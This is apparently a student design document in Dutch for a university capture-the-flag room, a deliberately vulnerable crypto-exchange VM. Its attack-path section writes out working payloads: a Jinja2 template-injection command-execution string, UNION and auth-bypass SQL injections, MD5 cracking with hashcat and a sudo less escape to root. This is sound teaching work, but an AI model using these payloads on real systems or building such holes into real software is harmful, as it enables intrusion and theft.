# Planeetontwerp — Void-Chain (VS-TPL-01)

*Operatie Vanguard Space · Checkpoint CP1 · Ad Cyber Security, HvA · Blok 2, 2026/2027*

> Herschreven versie die de **werkelijke build** beschrijft: de portal draait op
> **Flask + SQLite** (geen PHP/Apache/MySQL). De drie originele Linux-vlaggen zijn
> intact; er zijn drie web-uitdagingen bijgekomen (OWASP Juice-Shop-stijl).

---

## Voorblad

| Veld | Waarde |
|------|--------|
| Crewnaam | void |
| Planeetnaam | Void-Chain |
| Klas | cs102 |
| Crewleden en rollen | Jason — Bouwmeester · Jeffayro — Kapitein/Navigator · Emre — Verkenner *(pas aan naar jullie verdeling)* |
| Datum | 02-12-2026 |
| Versie | concept |

---

## 1 Scenario

Void-Chain is een private cryptocurrency-exchange aan de rand van de Vanguard-sector.
Het platform groeide snel, maar de beveiliging bleef achter: de software is
verouderd en het portaal is haastig gebouwd.

Het scenario is gebaseerd op de grote exchange-hack van oktober 2026. Het doel van
de aanvaller is hetzelfde: via het publieke portaal binnenkomen en uiteindelijk de
hot wallet leegtrekken. Dat verklaart de opzet — een kwetsbaar uploadportaal aan de
voorkant, een database vol wallet- en gebruikersgegevens, en een slecht beveiligde
hot wallet waarvan de sleutel alleen voor root bereikbaar is.

---

## 2 Architectuur

Void-Chain is **één Linux-VM (Ubuntu Server)**. De portal is een **Python/Flask**-
applicatie met een **SQLite**-database — geen aparte MySQL- of Apache-service. Zo is
de machine als losse TryHackMe-room te spelen.

```
                 [ Aanvaller (Kali) ]
                         |
                       :80
              ┌───────────────────────┐
              │  Flask-portal (www-data)│
              │  - /            landing │
              │  - /careers     upload  │  →  SSTI → RCE
              │  - /reviews     reviews │  →  e-mail/hash disclosure
              │  - /account/... wallet  │  →  SQLi auth-bypass
              │  - /login       staff   │  →  SQLi (verborgen)
              │  - void.db (SQLite)     │
              └───────────────────────┘
                         |
     reverse shell → www-data → dev → root → /root/wallet
```

**Componenten en services:**

- **Poort 80 — Flask-portal** (draait als `www-data` via systemd). Bevat de publieke
  website (markten, reviews, registratie, wallet-dashboard), de CV-upload en de
  verborgen staff-login.
- **SQLite — `void.db`** (lokaal bestand, geen netwerkpoort). Twee werelden:
  `users` (fictieve staff → Linux-pad) en `accounts` (website-gebruikers → web-pad).
- **systemd-service** met *reset-on-boot*: bij elke start wordt `void.db` opnieuw
  opgebouwd en de uploadmap geleegd, zodat een webshell van de vorige speler niet
  blijft staan.
- **Root-only kluis** — `/root/wallet/keystore.json` + `/root/drain.py` + de echte
  hot-wallet. Alleen bereikbaar na privilege escalation.
- **Fictieve Linux-users** (`dev`, `support`) en geloofwaardige nep-bestanden maken
  de planeet realistisch.

> **Wijziging t.o.v. het eerste ontwerp:** poort 3306 (MySQL) en poort 8080
> (wallet-admin) zijn vervallen — de build gebruikt SQLite en kent geen aparte
> wallet-service. De "verouderde Apache"-kwetsbaarheid is vervangen door een echte
> *security misconfiguration* (`debug=True` + verbose SQL-fouten).

---

## 3 Aanvalspaden

**Eisen:** minstens één winnend pad van 3 vlaggen, minstens één dwaalspoor en
minstens zes kwetsbaarheden. Deze room heeft **zes vlaggen** (3 Linux + 3 web),
vier dwaalsporen en negen kwetsbaarheden.

### Winnend pad — de Linux-keten (3 vlaggen)

Je werkt vanaf je eigen Kali-machine. De browser gebruik je om binnen te komen;
daarna werk je in een reverse shell.

**Vlag 1 — `VOID{recruit_breach}` (upload → SSTI → RCE)**
Het careers-portaal controleert CV-uploads niet. Het geüploade bestand wordt door de
Jinja2-template-engine gehaald, dus een template-payload wordt uitgevoerd (SSTI).
Je uploadt `cv.pdf.html` met een payload, roept hem aan en krijgt een reverse shell
als `www-data`.

```
# payload in cv.pdf.html:
{{ cycler.__init__.__globals__.os.popen(request.args.get('c')).read() }}
# aanroepen:
GET /careers/uploads/cv.pdf.html?c=id
www-data$ cat flag1.txt   ->  VOID{recruit_breach}
```

**Vlag 2 — `VOID{db_breach}` (SQLi + hash kraken)**
De verborgen staff-login `/login` is kwetsbaar voor SQL-injectie. Via een UNION-
injectie trek je de `users`-tabel leeg en vind je de hash van `dev` (ongesalte MD5,
`21232f…1fc3` = `md5("admin")`). Kraken met rockyou, daarna `su dev`.

```
login: ' UNION SELECT user,pass_hash,3 FROM users-- -
hashcat -m 0 hash.txt rockyou.txt      # -> admin
su dev  (wachtwoord: admin)
dev$ cat /home/dev/flag2.txt  ->  VOID{db_breach}
```

**Vlag 3 — `VOID{hot_wallet_drained}` (sudo-misconfig → root → drain)**
`dev` mag `less` als root draaien zonder wachtwoord. Via de pager word je root,
daarna lees je de keystore en draai je de (gesimuleerde) drainer.

```
dev$ sudo -l            # (root) NOPASSWD: /usr/bin/less
dev$ sudo less /etc/profile   ->  typ: !/bin/bash
root# python3 /root/drain.py --key /root/wallet/keystore.json
       Transfer OK  ->  VOID{hot_wallet_drained}
```

### Tweede pad — de web-keten (3 vlaggen, OWASP Juice-Shop-stijl)

Volledig in de browser, los van de Linux-keten.

**Vlag 4 — `VOID{admin_sqli_bypass}` (SQLi auth-bypass)**
De account-login `/account/login` plakt invoer direct in de SQL-query. Met
`' OR '1'='1' --` log je in als het eerste account (admin) zonder de hele tabel te
zien. Het admin-dashboard toont de vlag.

**Vlag 5 — `VOID{account_takeover}` (IDOR → hash kraken → overname)**
`/api/profile/<username>` lekt per gebruiker de MD5-hash (IDOR, geen auth-check). Je
ontdekt gebruikersnamen via de reviews, vraagt hun hash op, kraakt die (zwakke
wachtwoorden in rockyou) en logt in — het dashboard van het slachtoffer toont de vlag.

**Vlag 6 — `VOID{pii_disclosure}` (progressieve PII-disclosure)**
De reviewlijst toont alleen auteur + korte tekst; het detail (`/reviews/<id>`) lekt de
e-mail. In het detail van de admin-review staat de vlag verstopt.

### Dwaalsporen (doodlopend, geen vlag)

1. **`.env` testnet-sleutel** — een leesbare private key die eruitziet als de jackpot,
   maar van een lege testnet-wallet is. `drain.py` weigert hem (saldo 0). De echte
   sleutel ligt in `/root/wallet/` en is alleen voor root.
2. **`/robots.txt` → `/admin-backup/`** — ziet eruit als een gelekte map, maar bevat
   alleen een plagende HTML-comment, geen echte vlag.
3. **`/backup/config.old`** — "gelekte" admin-credentials `admin:Winter2024!` die
   nergens werken (het echte admin-wachtwoord is anders).
4. **`/api/debug`** — hint over testgebruiker `root:toor` die niet bestaat.

---

## 4 Kwetsbaarheden (minimaal 6)

| # | Kwetsbaarheid | OWASP (2021) | Waar op de planeet | Vlag |
|---|---------------|--------------|--------------------|------|
| 1 | Unrestricted file upload + SSTI → RCE | A04 / A03 | `/careers` upload | 1 |
| 2 | SQL-injectie (staff-login, UNION) | A03 – Injection | `/login` → `users` | 2 |
| 3 | Zwakke wachtwoord-hashing (ongesalte MD5) | A02 – Cryptographic Failures | `users` + `accounts` | 2,5 |
| 4 | Onveilige sudo-rechten (`dev` mag `less` als root) | A04 / privesc | `/etc/sudoers.d/dev-less` | 3 |
| 5 | Root-leesbare wallet-sleutel (gevoelige data) | A02 / A05 | `/root/wallet/keystore.json` | 3 |
| 6 | Security misconfig (`debug=True` + verbose SQL-fouten) | A05 – Misconfiguration | Flask/Werkzeug op :80 | — |
| 7 | SQL-injectie auth-bypass (web-login) | A03 – Injection | `/account/login` | 4 |
| 8 | IDOR — hash-disclosure per user | A01 – Broken Access Control | `/api/profile/<user>` | 5 |
| 9 | PII-disclosure via review-details | A01 / A04 | `/reviews/<id>` | 6 |

**Onderbouwing.** De kwetsbaarheden passen bij een snel gegroeide, slecht
onderhouden exchange. De upload/SSTI en beide SQL-injecties horen bij een haastig
gebouwd portaal (A03/A04). De zwakke hashing en de root-leesbare sleutel zijn
cryptografische/opslag-fouten (A02/A05). De sudo-misconfig is een klassieke
beheerfout waarmee je root wordt. De IDOR en PII-disclosure horen bij een platform
dat te veel vertrouwen in de frontend legt (A01). Samen vormen ze één logische keten
van publiek portaal naar hot wallet, plus een parallel web-pad.

---

## 5 Planning

- **Week 1 (kick-off):** crew en rollen verdelen, scenario en planeetnaam vastleggen.
- **Week 2 (CP1):** architectuur, aanvalspaden en kwetsbaarheden uitgewerkt (dit doc).
- **Week 3:** VM opzetten, portal + webshell (vlag 1) werkend en getest.
- **Week 4:** SQLi + database (vlag 2), root + wallet (vlag 3), web-uitdagingen
  (vlag 4–6), dwaalsporen plaatsen, OVA exporteren en als room uploaden.
- **Week 5 (CP2):** room nalopen vanuit de aanvaller, privé delen met de docent,
  walkthrough en bronnen afronden.

**Rolverdeling (voorstel):** Kapitein bewaakt planning; Bouwmeester leidt de VM en
services; Verkenner test elk pad en de dwaalsporen; Navigator houdt het bouwdossier bij.

---

## 6 Bronnen

- Hashcat. (z.d.). *Hashcat – advanced password recovery.* https://hashcat.net/hashcat/
- OWASP Foundation. (2021). *OWASP Top 10:2021.* https://owasp.org/Top10/
- OWASP Foundation. (z.d.). *Juice Shop.* https://owasp.org/www-project-juice-shop/
- PortSwigger. (z.d.). *SQL injection.* https://portswigger.net/web-security/sql-injection
- PortSwigger. (z.d.). *Server-side template injection.* https://portswigger.net/web-security/server-side-template-injection
- GTFOBins. (z.d.). *less.* https://gtfobins.github.io/gtfobins/less/
- TryHackMe. (z.d.). *Create and share a room.* https://tryhackme.com/

*(Controleer de APA7-opmaak en vul aan met bronnen die jullie crew echt gebruikt.)*
